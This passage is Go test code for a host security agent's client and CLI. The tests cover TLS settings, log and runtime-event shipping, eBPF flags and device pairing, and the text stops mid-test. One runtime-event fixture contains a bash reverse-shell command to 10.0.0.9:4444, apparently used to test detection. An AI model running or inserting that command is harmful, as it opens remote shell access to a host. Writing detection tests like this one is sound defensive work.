func TestSnapshotRequestJSONModeAndHash(t *testing.T) {
	t.Parallel()
	req := SnapshotRequest{
		CollectedAt:   time.Date(2026, 12, 6, 12, 0, 0, 0, time.UTC),
		Facts:         models.SnapshotFacts{Host: models.HostMetadata{Hostname: "web-01"}},
		Tags:          map[string]string{"env": "prod"},
		SnapshotMode:  models.SnapshotModeFast,
		InventoryHash: "0123456789abcdef01234567",
	}
	raw, err := json.Marshal(req)
	if err != nil {
		t.Fatalf("marshal: %v", err)
	}
	if !strings.Contains(string(raw), `"snapshot_mode":"fast"`) {
		t.Errorf("json missing snapshot_mode: %s", raw)
	}
	if !strings.Contains(string(raw), `"inventory_hash":"0123456789abcdef01234567"`) {
		t.Errorf("json missing inventory_hash: %s", raw)
	}

	var decoded SnapshotRequest
	if err := json.Unmarshal(raw, &decoded); err != nil {
		t.Fatalf("unmarshal: %v", err)
	}
	if decoded.SnapshotMode != models.SnapshotModeFast || decoded.InventoryHash != req.InventoryHash {
		t.Fatalf("decoded mode/hash = %q/%q, want %q/%q",
			decoded.SnapshotMode, decoded.InventoryHash, req.SnapshotMode, req.InventoryHash)
	}

	empty, err := json.Marshal(SnapshotRequest{})
	if err != nil {
		t.Fatalf("marshal empty: %v", err)
	}
	if strings.Contains(string(empty), "snapshot_mode") || strings.Contains(string(empty), "inventory_hash") {
		t.Errorf("omitempty fields leaked: %s", empty)
	}
}

func TestNewClientHandlesNonTransportDefault(t *testing.T) {
	original := http.DefaultTransport
	http.DefaultTransport = roundTripperFunc(func(*http.Request) (*http.Response, error) {
		return nil, errors.New("stub transport")
	})
	t.Cleanup(func() { http.DefaultTransport = original })

	client := NewClient("http://example.test", "token", true)
	transport, ok := client.HTTP.Transport.(*http.Transport)
	if !ok {
		t.Fatalf("transport = %T, want *http.Transport", client.HTTP.Transport)
	}
	if transport.TLSClientConfig == nil || !transport.TLSClientConfig.InsecureSkipVerify {
		t.Error("insecure TLS config not applied to cloned transport")
	}
}

func TestNewClientTLSConfig(t *testing.T) {
	t.Parallel()
	for _, insecure := range []bool{false, true} {
		client := NewClient("https://example.test", "token", insecure)
		transport, ok := client.HTTP.Transport.(*http.Transport)
		if !ok {
			t.Fatalf("insecure=%v: transport = %T, want *http.Transport", insecure, client.HTTP.Transport)
		}
		cfg := transport.TLSClientConfig
		if cfg == nil {
			t.Fatalf("insecure=%v: TLSClientConfig = nil", insecure)
		}
		if cfg.MinVersion != tls.VersionTLS12 {
			t.Errorf("insecure=%v: MinVersion = %#x, want TLS 1.2", insecure, cfg.MinVersion)
		}
		if !reflect.DeepEqual(cfg.CurvePreferences, netutil.PreferredCurves()) {
			t.Errorf("insecure=%v: CurvePreferences = %v, want %v", insecure, cfg.CurvePreferences, netutil.PreferredCurves())
		}
		if !hasPQCCurve(cfg.CurvePreferences) {
			t.Errorf("insecure=%v: CurvePreferences = %v, want an ML-KEM hybrid", insecure, cfg.CurvePreferences)
		}
		if cfg.InsecureSkipVerify != insecure {
			t.Errorf("insecure=%v: InsecureSkipVerify = %v", insecure, cfg.InsecureSkipVerify)
		}
		if client.HTTP.Timeout != 15*time.Second {
			t.Errorf("insecure=%v: Timeout = %s, want 15s", insecure, client.HTTP.Timeout)
		}
	}
}

func hasPQCCurve(curves []tls.CurveID) bool {
	for _, curve := range curves {
		if netutil.IsPQCCurve(curve) {
			return true
		}
	}
	return false
}

func TestClientSubmitLogs(t *testing.T) {
	t.Parallel()
	want := LogsResponse{Accepted: 1, FindingsCreated: 1}
	srv, requests := captureServer(t, http.StatusOK, want)
	client := NewClient(srv.URL, "secret-token", false)

	req := LogsRequest{Events: []models.SecurityLogEvent{{
		Timestamp: time.Date(2026, 12, 6, 12, 0, 0, 0, time.UTC),
		Source:    "auth",
		Category:  "ssh_failed",
		Severity:  models.SeverityMedium,
		Actor:     "bob",
		SrcIP:     "10.0.0.9",
		Message:   "Failed password for invalid user bob from 10.0.0.9 port 2222 ssh2",
	}}}
	got, err := client.SubmitLogs(context.Background(), req)
	if err != nil {
		t.Fatalf("SubmitLogs() error = %v", err)
	}
	if got != want {
		t.Fatalf("SubmitLogs() = %+v, want %+v", got, want)
	}

	captured := <-requests
	if captured.method != http.MethodPost {
		t.Errorf("method = %s, want POST", captured.method)
	}
	if captured.path != "/api/v1/agent/logs" {
		t.Errorf("path = %s, want /api/v1/agent/logs", captured.path)
	}
	if ct := captured.header.Get("Content-Type"); ct != "application/json" {
		t.Errorf("Content-Type = %q, want application/json", ct)
	}
	if ce := captured.header.Get("Content-Encoding"); ce != "gzip" {
		t.Errorf("Content-Encoding = %q, want gzip", ce)
	}
	if auth := captured.header.Get("Authorization"); auth != "Bearer secret-token" {
		t.Errorf("Authorization = %q, want Bearer secret-token", auth)
	}

	zr, err := gzip.NewReader(bytes.NewReader(captured.body))
	if err != nil {
		t.Fatalf("gzip.NewReader: %v", err)
	}
	raw, err := io.ReadAll(zr)
	if err != nil {
		t.Fatalf("read gzip body: %v", err)
	}
	var sent LogsRequest
	if err := json.Unmarshal(raw, &sent); err != nil {
		t.Fatalf("decode gzip body: %v", err)
	}
	if !reflect.DeepEqual(sent, req) {
		t.Fatalf("sent request = %+v, want %+v", sent, req)
	}
}

func TestClientSubmitLogsRequiresToken(t *testing.T) {
	t.Parallel()
	client := NewClient("http://127.0.0.1:1", "", false)
	if _, err := client.SubmitLogs(context.Background(), LogsRequest{}); err == nil {
		t.Fatal("SubmitLogs() error = nil, want missing token error")
	}
}

const testAuthLine = "Dec  6 12:00:00 web-01 sshd[123]: Failed password for invalid user bob from 10.0.0.9 port 2222 ssh2\n"

func testLogOptions(t *testing.T) (collectors.LogCollectorOptions, string) {
	t.Helper()
	dir := t.TempDir()
	authPath := filepath.Join(dir, "auth.log")
	if err := os.WriteFile(authPath, []byte(testAuthLine), 0o600); err != nil {
		t.Fatalf("write auth log: %v", err)
	}
	cursorPath := filepath.Join(dir, "logs.cursor.json")
	missing := filepath.Join(dir, "missing.log")
	return collectors.LogCollectorOptions{
		CursorPath:    cursorPath,
		AuthLogPaths:  []string{authPath},
		AuditLogPaths: []string{missing},
		FirewallPaths: []string{missing},
	}, cursorPath
}

func TestCollectAndShipLogsPersistsCursorOnSuccess(t *testing.T) {
	t.Parallel()
	opts, cursorPath := testLogOptions(t)
	var submissions int32
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		atomic.AddInt32(&submissions, 1)
		w.Header().Set("Content-Type", "application/json")
		_ = json.NewEncoder(w).Encode(LogsResponse{Accepted: 1})
	}))
	defer srv.Close()
	client := NewClient(srv.URL, "secret-token", false)

	if err := collectAndShipLogs(context.Background(), config.DefaultAgentConfig(), client, opts); err != nil {
		t.Fatalf("collectAndShipLogs() error = %v", err)
	}
	if got := atomic.LoadInt32(&submissions); got != 1 {
		t.Fatalf("submissions = %d, want 1", got)
	}

	cursor, err := collectors.LoadLogCursor(cursorPath)
	if err != nil {
		t.Fatalf("LoadLogCursor() error = %v", err)
	}
	entry, ok := cursor.Files[opts.AuthLogPaths[0]]
	if !ok || entry.Offset <= 0 {
		t.Fatalf("cursor entry = %+v, want positive offset for %s", entry, opts.AuthLogPaths[0])
	}

	if err := collectAndShipLogs(context.Background(), config.DefaultAgentConfig(), client, opts); err != nil {
		t.Fatalf("second collectAndShipLogs() error = %v", err)
	}
	if got := atomic.LoadInt32(&submissions); got != 1 {
		t.Fatalf("submissions after consumed cursor = %d, want 1", got)
	}
}

func TestCollectAndShipLogsKeepsCursorOnServerError(t *testing.T) {
	t.Parallel()
	opts, cursorPath := testLogOptions(t)
	var submissions int32
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		atomic.AddInt32(&submissions, 1)
		w.WriteHeader(http.StatusInternalServerError)
		_, _ = w.Write([]byte(`{"error":"boom"}`))
	}))
	defer srv.Close()
	client := NewClient(srv.URL, "secret-token", false)

	ctx, cancel := context.WithTimeout(context.Background(), 200*time.Millisecond)
	defer cancel()
	if err := collectAndShipLogs(ctx, config.DefaultAgentConfig(), client, opts); err == nil {
		t.Fatal("collectAndShipLogs() error = nil, want HTTP 500 failure")
	}
	if got := atomic.LoadInt32(&submissions); got == 0 {
		t.Fatal("server received no submissions, want at least one attempt")
	}
	if _, err := os.Stat(cursorPath); !errors.Is(err, os.ErrNotExist) {
		t.Fatalf("cursor file err = %v, want not-exist (events must be retried)", err)
	}

	// Cursor must remain empty so the next tick re-reads and re-ships the events.
	cursor, err := collectors.LoadLogCursor(cursorPath)
	if err != nil {
		t.Fatalf("LoadLogCursor() error = %v", err)
	}
	if len(cursor.Files) != 0 {
		t.Fatalf("cursor files = %+v, want empty", cursor.Files)
	}
}

func TestRunFlagsOptIn(t *testing.T) {
	t.Parallel()
	fs, rv := newRunFlagSet()
	if err := fs.Parse(nil); err != nil {
		t.Fatalf("parse: %v", err)
	}
	cfg := config.DefaultAgentConfig()
	cfg.LogsInterval = 0
	rv.apply(fs, &cfg)
	if cfg.LogsEnabled {
		t.Error("LogsEnabled = true by default, want false")
	}
	if cfg.LogsInterval != time.Minute {
		t.Errorf("LogsInterval = %s, want 1m", cfg.LogsInterval)
	}
	wantCursor := filepath.Join(filepath.Dir(defaultStateFile), "logs.cursor.json")
	if cfg.LogCursorFile != wantCursor {
		t.Errorf("LogCursorFile = %q, want %q", cfg.LogCursorFile, wantCursor)
	}

	fs2, rv2 := newRunFlagSet()
	err := fs2.Parse([]string{
		"--enable-logs",
		"--fim-paths", "/etc/app.conf,/opt/app.conf",
		"--logs-interval", "5s",
		"--log-cursor", "/tmp/cursor.json",
		"--state-file", "/tmp/state.token",
	})
	if err != nil {
		t.Fatalf("parse opt-in flags: %v", err)
	}
	cfg2 := config.DefaultAgentConfig()
	rv2.apply(fs2, &cfg2)
	if !cfg2.LogsEnabled {
		t.Error("LogsEnabled = false after --enable-logs, want true")
	}
	if cfg2.LogsInterval != 5*time.Second {
		t.Errorf("LogsInterval = %s, want 5s", cfg2.LogsInterval)
	}
	if cfg2.LogCursorFile != "/tmp/cursor.json" {
		t.Errorf("LogCursorFile = %q, want /tmp/cursor.json", cfg2.LogCursorFile)
	}
	if want := []string{"/etc/app.conf", "/opt/app.conf"}; !reflect.DeepEqual(cfg2.FIMPaths, want) {
		t.Errorf("FIMPaths = %v, want %v", cfg2.FIMPaths, want)
	}
}

func TestRunFlagsPreserveConfigWhenUnset(t *testing.T) {
	t.Parallel()
	fs, rv := newRunFlagSet()
	if err := fs.Parse([]string{"--state-file", ""}); err != nil {
		t.Fatalf("parse: %v", err)
	}
	cfg := config.DefaultAgentConfig()
	cfg.FIMPaths = []string{"/etc/from-config"}
	cfg.LogsEnabled = true
	cfg.LogCursorFile = "/var/lib/vulnfrog/configured.cursor.json"
	rv.apply(fs, &cfg)
	if !reflect.DeepEqual(cfg.FIMPaths, []string{"/etc/from-config"}) {
		t.Errorf("FIMPaths = %v, want config value preserved", cfg.FIMPaths)
	}
	if !cfg.LogsEnabled {
		t.Error("LogsEnabled = false, want config value preserved")
	}
	if cfg.LogCursorFile != "/var/lib/vulnfrog/configured.cursor.json" {
		t.Errorf("LogCursorFile = %q, want config value preserved", cfg.LogCursorFile)
	}
}

func testRuntimeEvents() []models.RuntimeEvent {
	return []models.RuntimeEvent{
		{
			Timestamp: time.Date(2026, 12, 7, 1, 2, 3, 0, time.UTC),
			Kind:      models.RuntimeKindExec,
			Severity:  models.SeverityHigh,
			RuleID:    "runtime-reverse-shell",
			PID:       4242,
			PPID:      1,
			UID:       0,
			Comm:      "bash",
			Exe:       "/bin/bash",
			Args:      "bash -i >& /dev/tcp/10.0.0.9/4444 0>&1",
		},
		{
			Timestamp: time.Date(2026, 12, 7, 1, 2, 4, 0, time.UTC),
			Kind:      models.RuntimeKindNetConnect,
			Severity:  models.SeverityMedium,
			PID:       4243,
			Comm:      "curl",
			DestIP:    "10.0.0.9",
			DestPort:  4444,
		},
	}
}

func TestClientSubmitRuntimeEvents(t *testing.T) {
	t.Parallel()
	want := RuntimeResponse{Accepted: 2, FindingsCreated: 1}
	srv, requests := captureServer(t, http.StatusOK, want)
	client := NewClient(srv.URL, "secret-token", false)

	req := RuntimeRequest{Events: testRuntimeEvents()}
	got, err := client.SubmitRuntimeEvents(context.Background(), req)
	if err != nil {
		t.Fatalf("SubmitRuntimeEvents() error = %v", err)
	}
	if got != want {
		t.Fatalf("SubmitRuntimeEvents() = %+v, want %+v", got, want)
	}

	captured := <-requests
	if captured.method != http.MethodPost {
		t.Errorf("method = %s, want POST", captured.method)
	}
	if captured.path != runtimePath {
		t.Errorf("path = %s, want %s", captured.path, runtimePath)
	}
	if ct := captured.header.Get("Content-Type"); ct != "application/json" {
		t.Errorf("Content-Type = %q, want application/json", ct)
	}
	if ce := captured.header.Get("Content-Encoding"); ce != "gzip" {
		t.Errorf("Content-Encoding = %q, want gzip", ce)
	}
	if auth := captured.header.Get("Authorization"); auth != "Bearer secret-token" {
		t.Errorf("Authorization = %q, want Bearer secret-token", auth)
	}

	zr, err := gzip.NewReader(bytes.NewReader(captured.body))
	if err != nil {
		t.Fatalf("gzip.NewReader: %v", err)
	}
	raw, err := io.ReadAll(zr)
	if err != nil {
		t.Fatalf("read gzip body: %v", err)
	}
	var sent RuntimeRequest
	if err := json.Unmarshal(raw, &sent); err != nil {
		t.Fatalf("decode gzip body: %v", err)
	}
	if !reflect.DeepEqual(sent, req) {
		t.Fatalf("sent request = %+v, want %+v", sent, req)
	}
}

func TestShipRuntimeEventsRequeuesOnServerFailure(t *testing.T) {
	t.Parallel()
	events := testRuntimeEvents()
	var fail int32 = 1
	var shipped int32
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if atomic.LoadInt32(&fail) == 1 {
			w.WriteHeader(http.StatusUnauthorized)
			_, _ = w.Write([]byte(`{"error":"unauthorized"}`))
			return
		}
		zr, err := gzip.NewReader(r.Body)
		if err != nil {
			t.Errorf("gzip.NewReader: %v", err)
			w.WriteHeader(http.StatusBadRequest)
			return
		}
		defer zr.Close()
		raw, err := io.ReadAll(zr)
		if err != nil {
			t.Errorf("read gzip body: %v", err)
			w.WriteHeader(http.StatusBadRequest)
			return
		}
		var req RuntimeRequest
		if err := json.Unmarshal(raw, &req); err != nil {
			t.Errorf("decode gzip body: %v", err)
			w.WriteHeader(http.StatusBadRequest)
			return
		}
		atomic.AddInt32(&shipped, int32(len(req.Events)))
		w.Header().Set("Content-Type", "application/json")
		_ = json.NewEncoder(w).Encode(RuntimeResponse{Accepted: len(req.Events)})
	}))
	defer srv.Close()

	client := NewClient(srv.URL, "secret-token", false)
	sensor := ebpf.NewSensor(ebpf.SensorOptions{MaxBuffer: 100})
	for _, evt := range events {
		sensor.Enqueue(evt)
	}

	if err := shipRuntimeEvents(context.Background(), sensor, client); err == nil {
		t.Fatal("shipRuntimeEvents() error = nil, want server failure")
	}
	atomic.StoreInt32(&fail, 0)
	if err := shipRuntimeEvents(context.Background(), sensor, client); err != nil {
		t.Fatalf("retry shipRuntimeEvents() error = %v", err)
	}
	if got := atomic.LoadInt32(&shipped); got != int32(len(events)) {
		t.Fatalf("shipped %d events after retry, want %d", got, len(events))
	}
	if got := sensor.DrainEvents(); len(got) != 0 {
		t.Fatalf("sensor still buffered %d events after retry", len(got))
	}
}

func TestClientSubmitRuntimeEventsRequiresToken(t *testing.T) {
	t.Parallel()
	client := NewClient("http://127.0.0.1:1", "", false)
	if _, err := client.SubmitRuntimeEvents(context.Background(), RuntimeRequest{}); err == nil {
		t.Fatal("SubmitRuntimeEvents() error = nil, want missing token error")
	}
}

func TestRunFlagsRuntimeSensor(t *testing.T) {
	t.Parallel()
	fs, rv := newRunFlagSet()
	if err := fs.Parse(nil); err != nil {
		t.Fatalf("parse: %v", err)
	}
	if *rv.runtimeInterval != 30*time.Second {
		t.Errorf("runtime-interval default = %s, want 30s", *rv.runtimeInterval)
	}
	cfg := config.DefaultAgentConfig()
	cfg.RuntimeInterval = 0
	rv.apply(fs, &cfg)
	if !cfg.EBPFEnabled || fs.Lookup("enable-ebpf").DefValue != "true" {
		t.Error("run should enable eBPF by default")
	}
	if cfg.RuntimeInterval != 30*time.Second {
		t.Errorf("RuntimeInterval = %s, want 30s fallback", cfg.RuntimeInterval)
	}

	fs2, rv2 := newRunFlagSet()
	if err := fs2.Parse([]string{"--enable-ebpf", "--runtime-interval", "15s"}); err != nil {
		t.Fatalf("parse flags: %v", err)
	}
	cfg2 := config.DefaultAgentConfig()
	cfg2.EBPFEnabled = false
	rv2.apply(fs2, &cfg2)
	if !cfg2.EBPFEnabled {
		t.Error("EBPFEnabled = false after --enable-ebpf, want true")
	}
	if cfg2.RuntimeInterval != 15*time.Second {
		t.Errorf("RuntimeInterval = %s, want 15s", cfg2.RuntimeInterval)
	}
}

func TestRunEBPFOverrides(t *testing.T) {
	for _, tc := range []struct {
		flags            []string
		configured, want bool
	}{
		{nil, false, false},
		{[]string{"--disable-ebpf"}, true, false},
		{[]string{"--enable-ebpf=false"}, true, false},
		{[]string{"--disable-ebpf=false"}, false, true},
		{[]string{"--enable-ebpf=false", "--disable-ebpf"}, true, false},
		{[]string{"--enable-ebpf", "--disable-ebpf=false"}, false, true},
		{[]string{"--disable-ebpf", "--enable-ebpf=false"}, true, false},
		{[]string{"--enable-ebpf", "--enable-ebpf"}, false, true},
		{[]string{"--disable-ebpf", "--disable-ebpf"}, true, false},
	} {
		fs, rv := newRunFlagSet()
		if err := fs.Parse(tc.flags); err != nil {
			t.Fatal(err)
		}
		if err := rv.validate(fs); err != nil {
			t.Fatal(err)
		}
		cfg := config.DefaultAgentConfig()
		cfg.EBPFEnabled = tc.configured
		rv.apply(fs, &cfg)
		if cfg.EBPFEnabled != tc.want {
			t.Errorf("%v: enabled = %t, want %t", tc.flags, cfg.EBPFEnabled, tc.want)
		}
	}
}

func TestEBPFFlagConflicts(t *testing.T) {
	for _, command := range []string{"run", "scan"} {
		for _, flags := range [][]string{
			{"--enable-ebpf", "--disable-ebpf"},
			{"--enable-ebpf=false", "--disable-ebpf=false"},
			{"--enable-ebpf=false", "--enable-ebpf"},
			{"--enable-ebpf", "--enable-ebpf=false"},
			{"--disable-ebpf", "--disable-ebpf=false"},
			{"--disable-ebpf=false", "--disable-ebpf"},
		} {
			args := append([]string{command}, flags...)
			code, _, stderr := captureCLIOutput(t, func() int { return runCLI(args) })
			if code != 2 || !strings.Contains(stderr, "--enable-ebpf conflicts with --disable-ebpf") {
				t.Errorf("%v: code %d, stderr %q", args, code, stderr)
			}
		}
	}
}

func stubUnavailableSensor(t *testing.T, startErr error, wantStarts int) {
	t.Helper()
	start, collect := startRuntimeSensorFn, collectAllFn
	var starts int
	t.Cleanup(func() {
		startRuntimeSensorFn, collectAllFn = start, collect
		if starts != wantStarts {
			t.Errorf("sensor started %d times, want %d", starts, wantStarts)
		}
	})
	startRuntimeSensorFn = func(*ebpf.Sensor, context.Context) error {
		starts++
		return startErr
	}
	collectAllFn = func(_ context.Context, opts collectors.Options) models.SnapshotFacts {
		return models.SnapshotFacts{Host: models.HostMetadata{Hostname: "posture-host"}, RuntimeSensor: opts.RuntimeSensor}
	}
}

func TestScanEBPFRequiresExplicitEnable(t *testing.T) {
	stubUnavailableSensor(t, nil, 3)
	cfg := filepath.Join(t.TempDir(), "agent.yaml")
	if err := os.WriteFile(cfg, []byte("runtime: {enabled: true}\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	for _, flags := range [][]string{
		nil, {"--disable-ebpf"}, {"--enable-ebpf=false"}, {"--disable-ebpf=false"}, {"--enable-ebpf"},
		{"--enable-ebpf", "--disable-ebpf=false"}, {"--disable-ebpf", "--enable-ebpf=false"},
		{"--enable-ebpf", "--enable-ebpf"}, {"--disable-ebpf", "--disable-ebpf"},
	} {
		enabled := slices.Contains(flags, "--enable-ebpf")
		t.Setenv("VULNFROG_ENABLE_EBPF", strconv.FormatBool(!enabled))
		args := append([]string{"scan", "--config", cfg, "--json"}, flags...)
		code, stdout, stderr := captureCLIOutput(t, func() int { return runCLI(args) })
		var facts models.SnapshotFacts
		if err := json.Unmarshal([]byte(stdout), &facts); err != nil || code != 0 || facts.Host.Hostname != "posture-host" {
			t.Fatalf("%v: code %d, err %v, stderr %q", args, code, err, stderr)
		}
		if enabled {
			if facts.RuntimeSensor == nil || !facts.RuntimeSensor.Enabled || facts.RuntimeSensor.Active || strings.Count(stderr, "ebpf sensor unavailable") != 1 {
				t.Errorf("explicit scan: sensor %+v, stderr %q", facts.RuntimeSensor, stderr)
			}
		} else if facts.RuntimeSensor != nil || stderr != "" {
			t.Errorf("%v: sensor %+v, stderr %q", args, facts.RuntimeSensor, stderr)
		}
	}
}

func TestRunDaemonEBPFUnavailableContinuesSnapshots(t *testing.T) {
	stubUnavailableSensor(t, errors.New("sensor start failed"), 1)
	var logs bytes.Buffer
	orig := log.Writer()
	log.SetOutput(&logs)
	defer log.SetOutput(orig)

	snapshots := make(chan SnapshotRequest, 2)
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case snapshotPath:
			req, _, ok := decodeSnapshotBody(t, r)
			if ok {
				snapshots <- req
			}
			_ = json.NewEncoder(w).Encode(SnapshotResponse{SnapshotID: "snap"})
		case "/api/v1/ingest/heartbeat":
			_ = json.NewEncoder(w).Encode(HeartbeatResponse{OK: true})
		default:
			t.Errorf("unexpected daemon request %s", r.URL.Path)
			http.NotFound(w, r)
		}
	}))
	defer srv.Close()
	cfg := config.DefaultAgentConfig()
	cfg.ServerURL, cfg.AgentToken = srv.URL, "agent-tok"
	ctx, cancel := context.WithCancel(t.Context())
	reload := make(chan os.Signal, 1)
	done := make(chan int, 1)
	go func() { done <- runDaemonWithReload(ctx, cfg, reload) }()
	defer func() {
		cancel()
		if code := <-done; code != 0 {
			t.Errorf("daemon exit %d", code)
		}
		if strings.Count(logs.String(), "ebpf sensor") != 1 || !strings.Contains(logs.String(), "continuing in posture-only mode") {
			t.Errorf("expected one fallback warning, got %s", logs.String())
		}
		if strings.Contains(logs.String(), "ebpf sensor:") || strings.Contains(logs.String(), "ebpf sensor inactive:") {
			t.Errorf("unexpected duplicate legacy ebpf warning:\n%s", logs.String())
		}
		if got := ebpfFallbackWarning("  ; ignored\n"); !strings.Contains(got, "(sensor did not activate)") {
			t.Errorf("empty reason fallback = %q", got)
		}
	}()
	for i := range 2 {
		if i > 0 {
			reload <- os.Interrupt
		}
		select {
		case req := <-snapshots:
			st := req.Facts.RuntimeSensor
			if req.Facts.Host.Hostname != "posture-host" || st == nil || !st.Enabled || st.Active || st.Mode != models.RuntimeModeUnavailable || st.Reason == "" {
				t.Fatalf("snapshot %d: host %q, sensor %+v", i, req.Facts.Host.Hostname, st)
			}
		case <-time.After(5 * time.Second):
			t.Fatalf("missing posture snapshot %d", i)
		}
	}
}

func captureCLIOutput(t *testing.T, fn func() int) (int, string, string) {
	t.Helper()
	outR, outW, err := os.Pipe()
	if err != nil {
		t.Fatalf("stdout pipe: %v", err)
	}
	errR, errW, err := os.Pipe()
	if err != nil {
		t.Fatalf("stderr pipe: %v", err)
	}
	origOut, origErr := os.Stdout, os.Stderr
	os.Stdout, os.Stderr = outW, errW
	code := fn()
	os.Stdout, os.Stderr = origOut, origErr
	_ = outW.Close()
	_ = errW.Close()

	var stdout, stderr bytes.Buffer
	_, _ = io.Copy(&stdout, outR)
	_, _ = io.Copy(&stderr, errR)
	_ = outR.Close()
	_ = errR.Close()
	return code, stdout.String(), stderr.String()
}

func withStdin(t *testing.T, input string) {
	t.Helper()
	r, w, err := os.Pipe()
	if err != nil {
		t.Fatalf("stdin pipe: %v", err)
	}
	if _, err := io.WriteString(w, input); err != nil {
		t.Fatalf("write stdin: %v", err)
	}
	_ = w.Close()
	orig := os.Stdin
	os.Stdin = r
	t.Cleanup(func() {
		os.Stdin = orig
		_ = r.Close()
	})
}

func stubPairPollSleep(t *testing.T) {
	t.Helper()
	orig := pairPollSleep
	pairPollSleep = func(context.Context, time.Duration) error { return nil }
	t.Cleanup(func() { pairPollSleep = orig })
}

func TestPairCommandApproved(t *testing.T) {
	stubPairPollSleep(t)

	var mu sync.Mutex
	var startReq PairStartRequest
	var pollReqs []PairPollRequest
	var polls int32
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		switch r.URL.Path {
		case pairStartPath:
			var req PairStartRequest
			_ = json.NewDecoder(r.Body).Decode(&req)
			mu.Lock()
			startReq = req
			mu.Unlock()
			_ = json.NewEncoder(w).Encode(PairStartResponse{
				PairingID:       "pair-1",
				PairingCode:     "PAIR-1234",
				PollSecret:      "poll-secret",
				ExpiresAt:       time.Date(2026, 12, 7, 12, 0, 0, 0, time.UTC),
				IntervalSeconds: 1,
			})
		case pairPollPath:
			var req PairPollRequest
			_ = json.NewDecoder(r.Body).Decode(&req)
			mu.Lock()
			pollReqs = append(pollReqs, req)
			mu.Unlock()
			if atomic.AddInt32(&polls, 1) == 1 {
				w.WriteHeader(http.StatusAccepted)
				_ = json.NewEncoder(w).Encode(PairPollResponse{Status: "pending", IntervalSeconds: 1})
				return
			}
			_ = json.NewEncoder(w).Encode(PairPollResponse{
				Status:      "approved",
				HostID:      "host-1",
				WorkspaceID: "ws-1",
				AgentToken:  "paired-token",
			})
		default:
			w.WriteHeader(http.StatusNotFound)
		}
	}))
	defer srv.Close()

	stateFile := filepath.Join(t.TempDir(), "agent.token")
	code, stdout, stderr := captureCLIOutput(t, func() int {
		return runCLI([]string{"pair", "--server", srv.URL, "--state-file", stateFile, "--tag", "env=prod", "--tag", "pci"})
	})
	if code != 0 {
		t.Fatalf("exit = %d, want 0 (stderr: %s)", code, stderr)
	}
	for _, want := range []string{
		"Pairing code: PAIR-1234",
		"Approve on server: vulnfrog enroll approve PAIR-1234",
		"Waiting for approval (expires 2026-12-07T12:00:00Z)...",
		"Paired host host-1 in workspace ws-1 (token saved to " + stateFile + ")",
	} {
		if !strings.Contains(stdout, want) {
			t.Errorf("stdout missing %q:\n%s", want, stdout)
		}
	}

	token, err := loadAgentToken(stateFile)
	if err != nil {
		t.Fatalf("loadAgentToken() error = %v", err)
	}
	if token != "paired-token" {
		t.Errorf("saved token = %q, want paired-token", token)
	}
	info, err := os.Stat(stateFile)
	if err != nil {
		t.Fatalf("stat token file: %v", err)
	}
	if perm := info.Mode().Perm(); perm != 0o600 {
		t.Errorf("token file mode = %o, want 600", perm)
	}

	mu.Lock()
	gotStart := startReq
	gotPolls := append([]PairPollRequest(nil), pollReqs...)
	mu.Unlock()
	if gotStart.Tags["env"] != "prod" || gotStart.Tags["pci"] != "" {
		t.Errorf("pair start tags = %v, want env=prod and key-only pci", gotStart.Tags)
	}
	if gotStart.Tags == nil {
		t.Error("pair start tags = nil, want empty map when unset")
	}
	if gotStart.Hostname == "" || gotStart.Arch == "" {
		t.Errorf("pair start missing host metadata: %+v", gotStart)
	}
	if len(gotPolls) != 2 {
		t.Fatalf("poll calls = %d, want 2", len(gotPolls))
	}
	for _, poll := range gotPolls {
		if poll.PairingID != "pair-1" || poll.PollSecret != "poll-secret" {
			t.Errorf("poll request = %+v, want pairing id and secret", poll)
		}
	}
}

func TestPairCommandWorkspaceSelection(t *testing.T) {
	cases := []struct {
		name string
		env  string
		args []string
		want string
	}{
		{name: "flag", env: "", args: []string{"--workspace", "ws_flag"}, want: "ws_flag"},
		{name: "env", env: "ws_env", want: "ws_env"},
		{name: "flag overrides env", env: "ws_env", args: []string{"--workspace", "ws_flag"}, want: "ws_flag"},
		{name: "trimmed env", env: "  ws_trimmed  ", want: "ws_trimmed"},
		{name: "none", env: "", want: ""},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			t.Setenv("VULNFROG_WORKSPACE", tc.env)
			var mu sync.Mutex
			var startReq PairStartRequest
			srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
				w.Header().Set("Content-Type", "application/json")
				if r.URL.Path != pairStartPath {
					w.WriteHeader(http.StatusNotFound)
					return
				}
				var req PairStartRequest
				_ = json.NewDecoder(r.Body).Decode(&req)
				mu.Lock()
				startReq = req
				mu.Unlock()
				_ = json.NewEncoder(w).Encode(PairStartResponse{
					PairingID:       "pair-1",
					PairingCode:     "PAIR-1234",
					PollSecret:      "poll-secret",
					ExpiresAt:       time.Now().Add(time.Minute),
					IntervalSeconds: 5,
				})
			}))
			defer srv.Close()

			stateFile := filepath.Join(t.TempDir(), "agent.token")
			args := []string{"pair", "--server", srv.URL, "--state-file", stateFile, "--non-blocking"}
			args = append(args, tc.args...)
			code, _, stderr := captureCLIOutput(t, func() int {
				return runCLI(args)
			})
			if code != 0 {
				t.Fatalf("exit = %d, want 0 (stderr: %s)", code, stderr)
			}
			mu.Lock()
			got := startReq.WorkspaceID
			mu.Unlock()
			if got != tc.want {
				t.Fatalf("workspace_id = %q, want %q", got, tc.want)
			}
		})
	}
}

func TestPairCommandRejectsInvalidWorkspace(t *testing.T) {
	invalid := []string{"bad workspace", "bad\nworkspace", strings.Repeat("w", 129)}
	for _, ws := range invalid {
		code, _, stderr := captureCLIOutput(t, func() int {
			return runCLI([]string{"pair", "--workspace", ws})
		})
		if code != 2 {
			t.Errorf("workspace %q exit = %d, want 2", ws, code)
		}
		if !strings.Contains(stderr, "invalid --workspace") {
			t.Errorf("workspace %q stderr = %q, want invalid --workspace", ws, stderr)
		}
	}
	t.Setenv("VULNFROG_WORKSPACE", "bad env")
	code, _, stderr := captureCLIOutput(t, func() int {
		return runCLI([]string{"pair"})
	})
	if code != 2 || !strings.Contains(stderr, "invalid --workspace") {
